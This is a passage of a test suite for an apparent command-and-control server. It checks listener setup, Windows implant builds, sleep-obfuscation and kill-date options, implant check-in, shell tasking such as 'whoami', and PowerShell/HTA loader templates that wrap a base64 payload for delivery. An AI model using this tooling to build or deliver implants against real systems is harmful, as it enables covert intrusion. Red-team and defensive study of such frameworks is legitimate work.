    # Listeners are immutable: any PATCH field but `enabled` is a 400, and the
    # row is left untouched.
    response = client.patch("/api/v1/listeners/#{listener_id}", headers,
      %({"port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"host":"10.0.0.1"}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"name":"renamed"}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"sleep":60}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"kind":"tcp"}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"notes":"x"}))
    response.status_code.should eq 400
    response = client.get("/api/v1/listeners/#{listener_id}", headers)
    untouched = JSON.parse(response.body)["listener"]
    untouched["port"].as_i.should eq port
    untouched["host"].as_s.should eq "127.0.0.1"
    untouched["name"].as_s.should eq "spec-main"

    # Clear the bind-conflicted row so it does not shadow the listing below.
    client.delete("/api/v1/listeners/#{conflict_id}", headers).status_code.should eq 200

    # Creation honours the enabled kill switch: a disabled listener is
    # created UNBOUND (row kept, no socket) until toggled on; a present
    # non-boolean enabled is a 400 (the PATCH strictness).
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-disabled","host":"127.0.0.1","port":#{port + 100},"enabled":false}))
    response.status_code.should eq 201
    disabled = JSON.parse(response.body)["listener"]
    disabled["enabled"].as_bool.should be_false
    disabled["listening"].as_bool.should be_false
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-badflag","host":"127.0.0.1","port":#{port + 100},"enabled":"yes"}))
    response.status_code.should eq 400
    client.delete("/api/v1/listeners/#{disabled["id"].as_s}", headers).status_code.should eq 200

    # The enabled toggle is the only mutable field: disabling closes the
    # socket, enabling re-binds it.
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"enabled":false}))
    JSON.parse(response.body)["listener"]["enabled"].as_bool.should be_false
    raised = false
    begin
      HTTP::Client.get("http://127.0.0.1:#{port}/api/v1/agents")
    rescue IO::Error
      raised = true
    end
    raised.should be_true
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"enabled":true}))
    JSON.parse(response.body)["listener"]["enabled"].as_bool.should be_true
    response = HTTP::Client.get("http://127.0.0.1:#{port}/api/v1/agents")
    response.status_code.should eq 404

    # Delete closes the socket and removes the record. (spec-main stays for
    # the check-in specs, so use a throwaway listener for this.)
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-temp","host":"127.0.0.1","port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 201
    temp_id = JSON.parse(response.body)["listener"]["id"].as_s
    response = client.delete("/api/v1/listeners/#{temp_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["ok"].as_bool.should be_true
    response = client.get("/api/v1/listeners/#{temp_id}", headers)
    response.status_code.should eq 404
    raised = false
    begin
      HTTP::Client.get("http://127.0.0.1:#{Halite::TEST_LISTENER_PORT2}/api/v1/agents")
    rescue IO::Error
      raised = true
    end
    raised.should be_true

    # Listing shows the listeners with counts and runtime status. Other spec
    # files may have created listeners before this one runs (the suite shares
    # a single database and the spec-file load order is not fixed), so filter
    # to the one this example left behind.
    response = client.get("/api/v1/listeners", headers)
    response.status_code.should eq 200
    listed = JSON.parse(response.body)["listeners"].as_a
      .select { |l| l["name"].as_s == "spec-main" }
    listed.size.should eq 1
    listed.all? { |l| l["listening"].as_bool? }

    # spec-main stays for the check-in specs; the next test cleans it up.
  end

  it "serves the bind-address list" do
    client = api_client
    headers = auth_headers

    # Auth like every other /api/v1 route (AuthHandler).
    response = HTTP::Client.get("#{base_url}/api/v1/bind-addresses")
    response.status_code.should eq 401

    response = client.get("/api/v1/bind-addresses", headers)
    response.status_code.should eq 200
    addresses = JSON.parse(response.body)["addresses"].as_a.map(&.as_s)
    addresses.should_not be_empty
    addresses.should eq addresses.uniq
    addresses.all? { |address| !address.empty? }
    # The stable wildcard/loopback candidates come first, in order.
    addresses.first(4).should eq ["0.0.0.0", "127.0.0.1", "::", "::1"]

    # Configured addresses join the list: a listener row's host the
    # machine does not own must still appear (the local group is the
    # machine's, the configured group is the server's). The row is
    # throwaway — the suite shares one database, so clean it up.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-bindaddr","host":"192.0.2.77","port":39911}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s
    response = client.get("/api/v1/bind-addresses", headers)
    addresses = JSON.parse(response.body)["addresses"].as_a.map(&.as_s)
    addresses.should contain("192.0.2.77")
    addresses.should eq addresses.uniq
    client.delete("/api/v1/listeners/#{listener_id}", headers).status_code.should eq 200
  end

  it "generates payloads from a listener" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-builds","host":"10.0.0.5","port":4444,"sleep":60,"jitter":5}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s

    # One-shot: the build is queued in a single call — with NO agent. Host/
    # port are snapshotted from the listener; sleep/jitter are inherited; the
    # name arrives with a path component and gets sanitized.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"artifact":"exe","arch":"x64","name":"sub/beacon.exe"}))
    response.status_code.should eq 202
    body = JSON.parse(response.body)
    body.as_h.has_key?("agent").should be_false # no agent is minted at build time
    payload = body["payload"]
    payload["agent_id"].raw.should be_nil
    payload["status"].as_s.should eq "building"
    payload["name"].as_s.should eq "beacon.exe"
    payload["host"].as_s.should eq "10.0.0.5"
    payload["port"].as_i.should eq 4444
    payload["listener_id"].as_s.should eq listener_id
    payload["debug"].as_bool.should be_false # debug builds are opt-in
    payload_id = payload["id"].as_i64

    # The server compiles the implant itself (real tree + mingw when
    # available; the stub tree otherwise — see spec_helper).
    payload = wait_for_payload(client, headers, payload_id)
    payload["status"].as_s.should eq "ready"
    payload["size"].as_i.should be > 0

    # No agents exist yet; only the listener's payload count moved.
    response = client.get("/api/v1/listeners/#{listener_id}", headers)
    counted = JSON.parse(response.body)["listener"]
    counted["agent_count"].as_i.should eq 0
    counted["payload_count"].as_i.should eq 1

    # Download serves the artifact: a PE image for the requested arch (real
    # mode) or the stub's compiler fingerprint (stub mode).
    response = assert_payload_artifact(client, headers, payload_id, "x64")
    response.headers["Content-Disposition"]?.should_not be_nil
    response.headers["Content-Disposition"].should contain "beacon.exe"

    # The dropper scenario: download authenticated via ?token= query.
    response = HTTP::Client.get(
      "http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/payloads/#{payload_id}/download?token=#{Halite::TEST_TOKEN}")
    response.status_code.should eq 200
    assert_payload_artifact(client, headers, payload_id, "x64")

    # Per-build sleep/jitter overrides; defaults fall back to the listener.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"sleep":10,"jitter":0}))
    response.status_code.should eq 202
    overridden = JSON.parse(response.body)["payload"]
    overridden["sleep"].as_i.should eq 10
    overridden["jitter"].as_i.should eq 0
    wait_for_payload(client, headers, overridden["id"].as_i64)

    # x86 requests route to the 32-bit compiler and yield an i386 image.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"arch":"x86"}))
    response.status_code.should eq 202
    payload = wait_for_payload(client, headers, JSON.parse(response.body)["payload"]["id"].as_i64)
    payload["status"].as_s.should eq "ready"
    assert_payload_artifact(client, headers, payload["id"].as_i64, "x86")

    # Debug builds flag the record; the builder bakes -DHALITE_DEBUG in (the
    # implant then logs a detail line per protocol step to stderr).
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"debug":true}))
    response.status_code.should eq 202
    debugged = JSON.parse(response.body)["payload"]
    debugged["debug"].as_bool.should be_true
    debugged_payload = wait_for_payload(client, headers, debugged["id"].as_i64)
    debugged_payload["status"].as_s.should eq "ready"

    # Delete removes the record (and its files).
    response = client.delete("/api/v1/payloads/#{payload_id}", headers)
    response.status_code.should eq 200
    JSON.parse(response.body)["ok"].as_bool.should be_true
    response = client.get("/api/v1/payloads/#{payload_id}", headers)
    response.status_code.should eq 404

    # Cleanup: deleting the listener nulls the payload attribution but keeps
    # the record (build history survives).
    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
    response = client.get("/api/v1/payloads", headers)
    survivor = JSON.parse(response.body)["payloads"].as_a
      .find { |p| p["id"].as_i64? == overridden["id"].as_i64? }
    survivor.should_not be_nil
    survivor.not_nil!["listener_id"].raw.should be_nil
  end

  it "snapshots the listener profile or a per-build override" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-profile-override","host":"10.0.0.6","port":4444,
         "profile":{"checkin_delay":60,"http":{"uri":"/api/v1/imp/checkin"}}}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # No profile field: the payload snapshots the listener's profile.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"name":"inherited.exe"}))
    response.status_code.should eq 202
    inherited = JSON.parse(response.body)["payload"]
    inherited["profile"]["checkin_delay"].as_i.should eq 60
    inherited["profile"]["http"]["uri"].as_s.should eq "/api/v1/imp/checkin"

    # A per-build override (object form) replaces it for THIS build only.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"name":"overridden.exe","profile":{"checkin_delay":90,"http":{"uri":"/other"}}}))
    response.status_code.should eq 202
    overridden = JSON.parse(response.body)["payload"]
    overridden["profile"]["checkin_delay"].as_i.should eq 90
    overridden["profile"]["http"]["uri"].as_s.should eq "/other"
    overridden_id = overridden["id"].as_i64
    wait_for_payload(client, headers, overridden_id)

    # The builder baked the OVERRIDE's profile into the build's gen header.
    gen = File.read(File.join(Halite::Builder.payload_dir(overridden_id),
      "gen", "pic_profile.h"))
    gen.should contain "#define HALITE_PROFILE_CHECKIN_DELAY 90"

    # ... and the JSON-string form is accepted the same way (same
    # acceptance as the listener route).
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %q({"name":"stringed.exe","profile":"{\"checkin_delay\":30}"}))
    response.status_code.should eq 202
    JSON.parse(response.body)["payload"]["profile"]["checkin_delay"].as_i.should eq 30

    # The listener itself is untouched: a later bare build still inherits.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"name":"again.exe"}))
    response.status_code.should eq 202
    JSON.parse(response.body)["payload"]["profile"]["checkin_delay"].as_i.should eq 60

    # A bad override is a 400 before anything persists.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"name":"broken.exe","profile":{"checkin_delay":99999}}))
    response.status_code.should eq 400

    # Cleanup (deleting the listener nulls the payload attribution).
    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
  end

  it "accepts an optional kill date on payload builds" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-killdate","host":"10.0.0.5","port":4444}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # A valid kill date is accepted and rides the payload record ...
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"kill_date":"2030-06-15"}))
    response.status_code.should eq 202
    payload = JSON.parse(response.body)["payload"]
    payload["kill_date"].as_s.should eq "2030-06-15"
    payload_id = payload["id"].as_i64

    # ... and persists (the record survives the build kickoff).
    response = client.get("/api/v1/payloads/#{payload_id}", headers)
    JSON.parse(response.body)["payload"]["kill_date"].as_s.should eq "2030-06-15"

    # The builder renders it as UTC-midnight epoch seconds into the build
    # defines. Pinned directly: the stub tree's Makefile ignores defines,
    # so a real-toolchain build is the only place they surface otherwise.
    record = Halite.store.payload(payload_id).not_nil!
    Halite.builder.defines_for(record)
      .should contain "-DHALITE_KILL_EPOCH=#{Time.utc(2030, 6, 15).to_unix}"
    # The build itself completes with the define baked in.
    built = wait_for_payload(client, headers, payload_id)
    built["status"].as_s.should eq "ready"

    # No kill date: the field is null and no epoch define is baked.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    plain = JSON.parse(response.body)["payload"]
    plain["kill_date"].raw.should be_nil
    plain_record = Halite.store.payload(plain["id"].as_i64).not_nil!
    Halite.builder.defines_for(plain_record).should_not contain "HALITE_KILL_EPOCH"
    wait_for_payload(client, headers, plain["id"].as_i64)

    # Malformed, out-of-range and impossible dates are rejected with a 400
    # (nothing is persisted for them).
    [%({"kill_date":"2030-6-5"}),   # not zero-padded ISO
     %({"kill_date":"not-a-date"}), # garbage
     %({"kill_date":"1999-12-31"}), # year below the 2000-2100 range
     %({"kill_date":"2101-01-01"}), # year above the range
     %({"kill_date":"2030-02-30"})  # impossible calendar date
    ].each do |body|
      response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, body)
      response.status_code.should eq 400
      JSON.parse(response.body)["error"].as_s.should_not be_empty
    end

    # Cleanup: the listener deletion nulls the payload attribution but keeps
    # the records (build history survives).
    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
  end

  it "accepts sleep obfuscation choices on payload builds" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-sleepobf","host":"10.0.0.6","port":4444}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # Non-default techniques/masks are accepted and ride the record ...
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"sleep_tech":"ekko","sleep_mask":"rc4"}))
    response.status_code.should eq 202
    payload = JSON.parse(response.body)["payload"]
    payload["sleep_tech"].as_s.should eq "ekko"
    payload["sleep_mask"].as_s.should eq "rc4"
    payload_id = payload["id"].as_i64

    # ... persist (the record survives the build kickoff) ...
    response = client.get("/api/v1/payloads/#{payload_id}", headers)
    persisted = JSON.parse(response.body)["payload"]
    persisted["sleep_tech"].as_s.should eq "ekko"
    persisted["sleep_mask"].as_s.should eq "rc4"

    # ... and the builder renders them as -D defines (pinned directly: the
    # stub tree's Makefile ignores defines, like the kill-date spec above).
    record = Halite.store.payload(payload_id).not_nil!
    defines = Halite.builder.defines_for(record)
    defines.should contain %(-DHALITE_SLEEP_TECH='"ekko"')
    defines.should contain %(-DHALITE_SLEEP_MASK='"rc4"')

    # The in-image cipher masks are accepted too, and bake their defines
    # (the ciphers themselves are KAT-verified in sleep_cipher_spec.cr).
    ["aes", "chacha20", "salsa20"].each do |mask|
      response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
        %({"sleep_mask":#{mask.to_json}}))
      response.status_code.should eq 202
      payload = JSON.parse(response.body)["payload"]
      payload["sleep_mask"].as_s.should eq mask
      mask_record = Halite.store.payload(payload["id"].as_i64).not_nil!
      mask_defines = Halite.builder.defines_for(mask_record)
      mask_defines.should contain %(-DHALITE_SLEEP_MASK='"#{mask}"')
      wait_for_payload(client, headers, payload["id"].as_i64)
    end

    # Defaults (win32/none) persist as such and bake NO defines.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    plain = JSON.parse(response.body)["payload"]
    plain["sleep_tech"].as_s.should eq "win32"
    plain["sleep_mask"].as_s.should eq "none"
    plain_record = Halite.store.payload(plain["id"].as_i64).not_nil!
    plain_defines = Halite.builder.defines_for(plain_record)
    plain_defines.should_not contain "HALITE_SLEEP_TECH"
    plain_defines.should_not contain "HALITE_SLEEP_MASK"

    # Both builds complete (the stub tree ignores the defines).
    wait_for_payload(client, headers, payload_id)
    wait_for_payload(client, headers, plain["id"].as_i64)

    # Unknown techniques/masks are rejected with a 400.
    [%({"sleep_tech":"sleepex"}), %({"sleep_tech":"foliage ","sleep_mask":"rc4"}),
     %({"sleep_mask":"des"}),      %({"sleep_mask":""})
    ].each do |body|
      response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, body)
      response.status_code.should eq 400
      JSON.parse(response.body)["error"].as_s.should_not be_empty
    end

    # Cleanup.
    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
  end

  it "registers agents when implants check in with a payload" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-registrar","host":"127.0.0.1","port":4444,"sleep":60,"jitter":5}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # Build a payload; no agent exists until something checks in with it.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    payload_id = JSON.parse(response.body)["payload"]["id"].as_i64
    wait_for_payload(client, headers, payload_id)

    # Neither an identity nor a payload id is a 400 ...
    response = client.post("/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body)
    response.status_code.should eq 400
    parse_implant_reply(response.body).error.should eq "agent_id or payload_id is required"

    # ... and an unknown payload id is a 404.
    response = client.post("/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: 999_999_i64))
    response.status_code.should eq 404
    parse_implant_reply(response.body).error.should eq "unknown payload"

    # FIRST check-in with the payload id registers the agent: named after the
    # implant's hostname, key minted and returned ONCE (RS_AGENT_ID/RS_KEY),
    # and the record is fully initialized right away (registration *is* the
    # first check-in).
    # (Quadruple backslashes: %(...) eats one level, JSON needs another.)
    identity = %({"hostname":"REG-PC","username":"op","os":"Windows 11 Pro 10.0.26100","arch":"x64","pid":99,"ppid":1,"exe":"C:\\\\Temp\\\\geode.exe","uptime_seconds":60})
    response = client.post("/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: payload_id, os_info: JSON.parse(identity)))
    response.status_code.should eq 200
    info = parse_implant_reply(response.body)
    agent_id = info.agent_id.not_nil!
    key = info.key.not_nil!
    key.should_not be_empty
    info.sleep.should eq 60 # the payload's baked beacon config
    info.jitter.should eq 5
    info.tasks.should be_empty

    response = client.get("/api/v1/agents/#{agent_id}", headers)
    response.status_code.should eq 200
    agent = JSON.parse(response.body)["agent"]
    agent["name"].as_s.should eq "REG-PC"
    agent["hostname"].as_s.should eq "REG-PC"
    agent["username"].as_s.should eq "op"
    agent["first_seen"].raw.should_not be_nil
    agent["last_seen"].raw.should_not be_nil
    agent["listener_id"].as_s.should eq listener_id

    # The payload now knows its agent ...
    response = client.get("/api/v1/payloads/#{payload_id}", headers)
    JSON.parse(response.body)["payload"]["agent_id"].as_s.should eq agent_id

    # ... and the agent runs the normal keyed check-in flow from here on.
    response = client.post("/api/v1/agents/#{agent_id}/tasks", headers,
      %({"type":"shell","args":{"command":"whoami"}}))
    response.status_code.should eq 201
    task_id = JSON.parse(response.body)["task"]["id"].as_i64
    response = client.post("/api/v1/implant/checkin", implant_headers(key),
      implant_checkin_body(agent_id: agent_id))
    response.status_code.should eq 200
    parse_implant_reply(response.body).tasks.size.should eq 1

    # A CLONED payload checking in is a NEW agent: every implant instance
    # registers as itself.
    response = client.post("/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: payload_id,
        os_info: JSON.parse(%({"hostname":"REG-PC-2"}))))
    response.status_code.should eq 200
    parse_implant_reply(response.body).agent_id.should_not eq agent_id

    # Without a hostname the agent falls back to a payload-based name.
    response = client.post("/api/v1/implant/checkin",
      HTTP::Headers{"Content-Type" => "application/octet-stream"},
      implant_checkin_body(payload_id: payload_id))
    response.status_code.should eq 200
    anon_id = parse_implant_reply(response.body).agent_id.not_nil!
    response = client.get("/api/v1/agents/#{anon_id}", headers)
    JSON.parse(response.body)["agent"]["name"].as_s.should eq "payload-#{payload_id}"

    client.delete("/api/v1/listeners/#{listener_id}", headers)
  end

  it "manages editable loader templates" do
    client = api_client
    headers = auth_headers

    # The ps1/hta bases are seeded into an empty loaders table; the list
    # carries metadata only (the body rides the single-get response).
    response = client.get("/api/v1/loaders", headers)
    response.status_code.should eq 200
    loaders = JSON.parse(response.body)["loaders"].as_a
    names = loaders.map { |l| l["name"].as_s }
    names.should contain "base-ps1"
    names.should contain "base-hta"
    loaders.each { |l| l.as_h.has_key?("body").should be_false }

    # The variable sidebar's source: the variables a template can reference.
    response = client.get("/api/v1/loaders/variables", headers)
    response.status_code.should eq 200
    variables = JSON.parse(response.body)["variables"].as_a.map { |v| v["name"].as_s }
    variables.should contain "payload.base64"

    # Create: the full template body rides the response.
    response = client.post("/api/v1/loaders", headers,
      %({"name":"spec-loader","kind":"ps1","body":"B64={{ payload.base64 }}"}))
    response.status_code.should eq 201
    loader = JSON.parse(response.body)["loader"]
    loader_id = loader["id"].as_i64
    loader["body"].as_s.should eq "B64={{ payload.base64 }}"
    loader["size"].as_i.should eq loader["body"].as_s.bytesize

    # Duplicate name is a 409; bad fields are 400s.
    client.post("/api/v1/loaders", headers,
      %({"name":"spec-loader","kind":"ps1","body":"x"})).status_code.should eq 409
    client.post("/api/v1/loaders", headers,
      %({"name":"spec-bad-kind","kind":"PS1","body":"x"})).status_code.should eq 400
    client.post("/api/v1/loaders", headers,
      %({"name":"spec-empty-body","kind":"ps1","body":""})).status_code.should eq 400
    client.post("/api/v1/loaders", headers,
      %({"kind":"ps1","body":"x"})).status_code.should eq 400

    # Single get includes the body; update replaces it.
    response = client.get("/api/v1/loaders/#{loader_id}", headers)
    JSON.parse(response.body)["loader"]["body"].as_s.should eq "B64={{ payload.base64 }}"
    response = client.put("/api/v1/loaders/#{loader_id}", headers,
      %({"body":"ID={{ payload.id }}"}))
    response.status_code.should eq 200
    JSON.parse(response.body)["loader"]["body"].as_s.should eq "ID={{ payload.id }}"

    client.delete("/api/v1/loaders/#{loader_id}", headers).status_code.should eq 200
    client.get("/api/v1/loaders/#{loader_id}", headers).status_code.should eq 404
  end

  it "renders a loader template around a bin payload" do
    client = api_client
    headers = auth_headers

    # Seed a ready bin payload + its blob directly — rendering only needs
    # the row and the file, not a build.
    blob = "MZ-spec-loader-blob"
    payload = Halite.store.create_payload("bin", "x64", "127.0.0.1", 8888, 60, 10, "spec-render.bin")
    Halite.store.update_payload(payload.id, "ready", blob.size.to_i64, "")
    Dir.mkdir_p(Halite::Builder.payload_dir(payload.id))
    File.write(Halite::Builder.payload_file(payload.id, "bin"), blob)
    blob_b64 = Base64.strict_encode(blob.to_slice)

    # A custom template renders with full Jinja variables; the output uses
    # CRLF and keeps its trailing newline. (\n in the JSON body = a real
    # newline in the stored template.)
    response = client.post("/api/v1/loaders", headers,
      %({"name":"spec-render-loader","kind":"ps1","body":"B64={{ payload.base64 }}\\nID={{ payload.id }}\\n"}))
    response.status_code.should eq 201
    loader_id = JSON.parse(response.body)["loader"]["id"].as_i64

    response = client.get("/api/v1/payloads/#{payload.id}/download?loader_id=#{loader_id}", headers)
    response.status_code.should eq 200
    response.headers["Content-Disposition"].should contain "spec-render.ps1"
    response.body.should eq "B64=#{blob_b64}\r\nID=#{payload.id}\r\n"

    # The seeded base templates embed the same blob: ps1 in its here-string,
    # hta around the whole ps1 script.
    seeds = JSON.parse(client.get("/api/v1/loaders", headers).body)["loaders"].as_a
    ps1_seed = seeds.find { |l| l["name"].as_s == "base-ps1" }.not_nil!
    response = client.get("/api/v1/payloads/#{payload.id}/download?loader_id=#{ps1_seed["id"].as_i64}", headers)
    response.status_code.should eq 200
    script = response.body
    script.should start_with "# geode implant loader"
    script.should contain "Add-Type -TypeDefinition"
    loader_payload(script).should eq blob
    # The blob rides in the template exactly once: a second placeholder (say
    # in a comment) would duplicate the whole base64 blob in the output.
    script.split(blob_b64).size.should eq 2

    hta_seed = seeds.find { |l| l["name"].as_s == "base-hta" }.not_nil!
    response = client.get("/api/v1/payloads/#{payload.id}/download?loader_id=#{hta_seed["id"].as_i64}", headers)
    response.status_code.should eq 200
    page = response.body
    page.should contain "<HTA:APPLICATION"
    page.should contain blob_b64
    page.split(blob_b64).size.should eq 2

    # Error contract: unknown/malformed loader ids, non-bin payloads and
    # templates that do not parse.
    client.get("/api/v1/payloads/#{payload.id}/download?loader_id=999999", headers)
      .status_code.should eq 404
    client.get("/api/v1/payloads/#{payload.id}/download?loader_id=abc", headers)
      .status_code.should eq 400

    exe_payload = Halite.store.create_payload("exe", "x64", "127.0.0.1", 8888, 60, 10, "spec-render.exe")
    response = client.get("/api/v1/payloads/#{exe_payload.id}/download?loader_id=#{loader_id}", headers)
    response.status_code.should eq 400
    JSON.parse(response.body)["error"].as_s.should contain "requires a 'bin' artifact"

    response = client.post("/api/v1/loaders", headers,
      %({"name":"spec-broken-loader","kind":"ps1","body":"{% if payload.id %}"}))
    response.status_code.should eq 201
    broken_id = JSON.parse(response.body)["loader"]["id"].as_i64
    response = client.get("/api/v1/payloads/#{payload.id}/download?loader_id=#{broken_id}", headers)
    response.status_code.should eq 400
    JSON.parse(response.body)["error"].as_s.should contain "loader template error"

    # ps1 is a loader template now, not a payload artifact kind.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-no-ps1-artifact","host":"127.0.0.1","port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"artifact":"ps1"}))
    response.status_code.should eq 400
    JSON.parse(response.body)["error"].as_s.should eq "artifact must be exe or bin"

    client.delete("/api/v1/loaders/#{loader_id}", headers)
    client.delete("/api/v1/loaders/#{broken_id}", headers)
    client.delete("/api/v1/payloads/#{payload.id}", headers)
    client.delete("/api/v1/payloads/#{exe_payload.id}", headers)
    client.delete("/api/v1/listeners/#{listener_id}", headers)
  end

  it "builds a raw PIC blob for manual-map loaders" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-bin","host":"127.0.0.1","port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # The bin artifact drives the Makefile's `pic` target: a -nostdlib PIC
    # link binified into a relocation-applied, import-free raw blob.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"artifact":"bin"}))
    response.status_code.should eq 202
    body = JSON.parse(response.body)
    payload = body["payload"]
    payload_id = payload["id"].as_i64
    # Default names track the artifact type.
    payload["name"].as_s.should eq "geode.bin"

    payload = wait_for_payload(client, headers, payload_id)
    payload["status"].as_s.should eq "ready"
    response = client.get("/api/v1/payloads/#{payload_id}/download", headers)
    response.status_code.should eq 200
    response.headers["Content-Disposition"].should contain ".bin"
    blob = response.body
    # Size reflects the raw blob (no ps1 wrapper).
    payload["size"].as_i.should eq blob.bytesize

    if Halite.stub_implant?
      blob.should eq "x86_64-w64-mingw32-gcc"
    else
      # The blob is still a PE image (MZ + x64 machine), but binify has
      # zeroed the header ImageBase: relocations were applied at base 0, so
      # a reflective loader's delta is just the load base.
      blob[0, 2].should eq "MZ"
      pe_machine(blob).should eq 0x8664_u16
      bytes = blob.to_slice
      le32 = ->(at : Int32) {
        bytes[at].to_u32 | bytes[at + 1].to_u32 << 8 |
        bytes[at + 2].to_u32 << 16 | bytes[at + 3].to_u32 << 24
      }
      lfanew = le32.call(0x3C).to_i
      # ImageBase: optional header (lfanew + 4 sig + 20 file header) + 0x18.
      le32.call(lfanew + 4 + 20 + 0x18).should eq 0_u32
    end

    client.delete("/api/v1/payloads/#{payload_id}", headers)
    client.delete("/api/v1/listeners/#{listener_id}", headers)
  end

  it "validates listener payload options" do
    client = api_client
    headers = auth_headers

    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-payload-validation","host":"127.0.0.1","port":#{Halite::TEST_LISTENER_PORT2}}))
    response.status_code.should eq 201
    listener_id = JSON.parse(response.body)["listener"]["id"].as_s

    # Unknown listener.
    response = client.post("/api/v1/listeners/deadbeefdeadbeef/payloads", headers, %({}))
    response.status_code.should eq 404

    # Bad artifact / arch / sleep / jitter.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"artifact":"dll"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"arch":"arm"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"sleep":0}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({"jitter":101}))
    response.status_code.should eq 400
    # The pic blob is x64-only.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers,
      %({"artifact":"bin","arch":"x86"}))
    response.status_code.should eq 400

    # Defaults: the listener's own sleep/jitter, a generated file name, and
    # no agent attached to the build.
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 202
    payload = JSON.parse(response.body)["payload"]
    payload["sleep"].as_i.should eq 30
    payload["jitter"].as_i.should eq 20
    payload["name"].as_s.should eq "geode.exe"
    payload["agent_id"].raw.should be_nil
    wait_for_payload(client, headers, payload["id"].as_i64)

    # Disabled listeners reject generation...
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"enabled":false}))
    response.status_code.should eq 200
    response = client.post("/api/v1/listeners/#{listener_id}/payloads", headers, %({}))
    response.status_code.should eq 409
    # ...but the old agent-first route is gone entirely. One-shot client on
    # purpose: an unmatched route never reads the request body, and Crystal's
    # HTTP server drops keep-alive connections that carry unread body bytes,
    # so probing it over the shared connection would kill that connection.
    # (headers.dup: one-shot calls mutate the object; see the note at top.)
    response = HTTP::Client.post(
      "http://127.0.0.1:#{Halite::TEST_PORT}/api/v1/agents/deadbeefdeadbeef/payloads",
      headers.dup, %({}))
    response.status_code.should eq 404

